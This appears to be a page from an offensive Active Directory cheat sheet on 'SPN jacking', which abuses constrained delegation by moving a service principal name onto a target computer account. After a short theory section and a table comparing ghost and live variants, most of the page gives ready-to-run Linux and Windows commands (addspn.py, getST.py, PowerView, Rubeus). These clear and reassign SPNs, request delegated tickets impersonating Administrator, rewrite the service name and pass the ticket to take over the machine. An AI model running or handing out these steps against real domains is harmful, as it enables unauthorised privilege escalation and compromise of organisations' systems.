---
title: "SPN Jacking"
order: 10
summary: "Constrained delegation chained with WriteSPN: move the SPN, not the delegation."
tags: [kerberos, constrained-delegation, spn, active-directory]
draft: false
---

## Theory

The entire attack relies on constrained delegation being configured somewhere
in the domain.

### The scenario

- `SRV01` is configured for constrained delegation to `time/DB01`.
- That means SRV01 can impersonate users **only** to DB01. We can change the
  service class, but not the host part, so we cannot simply point it at
  `time/WEB01`. WEB01 is the machine we actually want.
- We hold `WriteSPN`, or equivalent rights, over WEB01.
- We move the SPN `time/DB01` onto the WEB01 account. Note exactly what
  changed: the SPN on the **target** account, not the delegation list on the
  constrained delegation account.
- Now S4U is used to request a service ticket on behalf of another user for
  `time/DB01`. Since that SPN now resolves to WEB01, the ticket we get back is
  for WEB01 and is encrypted with WEB01's key.
- The service name inside the ticket is still `time/DB01` in plaintext, and
  that does not match WEB01, so we rewrite the service name before using it.
- Ticket passed, machine compromised.

### Why not just add any SPN to the target account?

Because the delegation list is the thing limiting us. The constrained
delegation account can only request tickets for SPNs already present in its
`msDS-AllowedToDelegateTo`. An arbitrary SPN written onto the target is not in
that list, so all it buys you is Kerberoasting. SPN jacking works precisely
because the SPN you move is one the delegating account is already allowed to
delegate to.

### Ghost vs live SPN

|  | Ghost (orphan) SPN jacking | Live SPN jacking |
| --- | --- | --- |
| **State of the SPN** | Orphaned. Listed in `msDS-AllowedToDelegateTo` but owned by no account | Live. Currently registered on a real, working account (e.g. `DB01$`) |
| **How it gets that way** | Old server decommissioned, renamed or deleted, or a custom service class removed, but the delegation entry was never cleaned up | Normal, healthy delegation to a real service |
| **Duplicate problem?** | None. No owner, so you can write it straight onto the target | Yes. AD rejects duplicate SPNs, so you must remove it from the owner first |
| **Rights needed** | `WriteSPN` on the target only (WEB01) | `WriteSPN` on the owner (DB01) **and** the target (WEB01) |
| **Steps** | Add SPN to target, S4U, altservice | Clear SPN on owner, add to target, S4U, altservice, restore |
| **Impact on production** | None | The real service on DB01 breaks while its SPN is gone, so keep the window short |
| **Noise** | Lower (1 change) | Higher (2 changes, an outage, more events) |
| **How to tell which one you have** | SPN lookup in the domain returns nothing | SPN lookup returns an account |
| **Cleanup** | Remove the SPN you added from the target | Remove it from the target and put it back on the original owner |

## Commands

### Linux

#### Live SPN

Clear the SPN from its original owner first.

```bash
python3 addspn.py <DC_IP> -u '<DOMAIN>\<USER>' -p '<PASSWORD>' -t '<TARGET>$' -c
```

`-t` the target account, `-c` clear.

Add the SPN to the targeted account.

```bash
python3 addspn.py <DC_IP> -u '<DOMAIN>\<USER>' -p '<PASSWORD>' --spn '<SPN>' -t '<TARGET>$' -dc-ip <DC_IP>
```

Request a service ticket for the target account.

```bash
getST.py -spn '<SPN>' -impersonate Administrator '<DOMAIN>/<DELEGATING_ACCOUNT>$' -hashes :<NT_HASH> -dc-ip <DC_IP>
```

Change the service name inside the ticket.

```bash
python3 tgssub/examples/tgssub.py -in <TICKET>.ccache -altservice "cifs/<TARGET>" -out newticket.ccache
```

> **Note:** sometimes the short computer name does not work, in the service
> ticket or in the request. If that happens, use the FQDN in both the service
> ticket and the target computer name.

Shortcut, doing the request and the service name swap in one command.

```bash
getST.py -spn '<SPN>' -impersonate Administrator '<DOMAIN>/<DELEGATING_ACCOUNT>$' -hashes :<NT_HASH> -dc-ip <DC_IP> -altservice "cifs/<TARGET>.<DOMAIN>"
```

#### Finding ghost SPNs

```bash
./ghostSPN.py --server <DC_IP> --domain '<DOMAIN>' --username '<DOMAIN>\<USER>' --password '<PASSWORD>' --check-dns
```

### Windows

#### Ghost SPN

You need `WriteSPN` or equivalent rights on the machine you want to
compromise. Enumerate with BloodHound, PowerView or dacledit.

Enumerate computers configured for constrained delegation.

```powershell
Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto
```

Check for orphaned SPNs on a constrained delegation computer.

```powershell
Get-ConstrainedDelegation -CheckOrphaned
```

Add the orphaned SPN to the machine you are targeting.

```powershell
Set-DomainObject -Identity $hostname -Set @{serviceprincipalname='<ORPHAN_SPN>'} -Verbose
```

Request a service ticket to the machine you want to compromise.

```powershell
.\Rubeus.exe s4u /domain:<DOMAIN> /user:<DELEGATING_ACCOUNT>$ /rc4:<NT_HASH> /impersonateuser:<USER_TO_IMPERSONATE> /msdsspn:"<ORPHAN_SPN>" /nowrap
```

`rc4` is the hash of the constrained delegation account, `msdsspn` is the
orphaned SPN.

Change the service name to the one you need.

```powershell
.\Rubeus.exe tgssub /ticket:<TICKET> /altservice:<SPN> /nowrap
```

Pass the ticket.

```powershell
.\Rubeus.exe ptt /ticket:<TICKET>
```

#### Live SPN jacking

No orphaned SPN needed here, a live one works.

Remove the SPN from its original account.

```powershell
Set-DomainObject -Identity DBSRV003 -Clear 'serviceprincipalname' -Verbose
```

Add the SPN to the targeted account.

```powershell
Set-DomainObject -Identity WEB01 -Set @{serviceprincipalname='dmserver/DBSRV003'} -Verbose
```

Request a service ticket to the machine you want to compromise.

```powershell
.\Rubeus.exe s4u /domain:<DOMAIN> /user:<DELEGATING_ACCOUNT>$ /rc4:<NT_HASH> /impersonateuser:<USER_TO_IMPERSONATE> /msdsspn:"<SPN>" /nowrap
```

Change the service name to the one you need.

```powershell
.\Rubeus.exe tgssub /ticket:<TICKET> /altservice:<SPN> /nowrap
```

Pass the ticket.

```powershell
.\Rubeus.exe ptt /ticket:<TICKET>
```
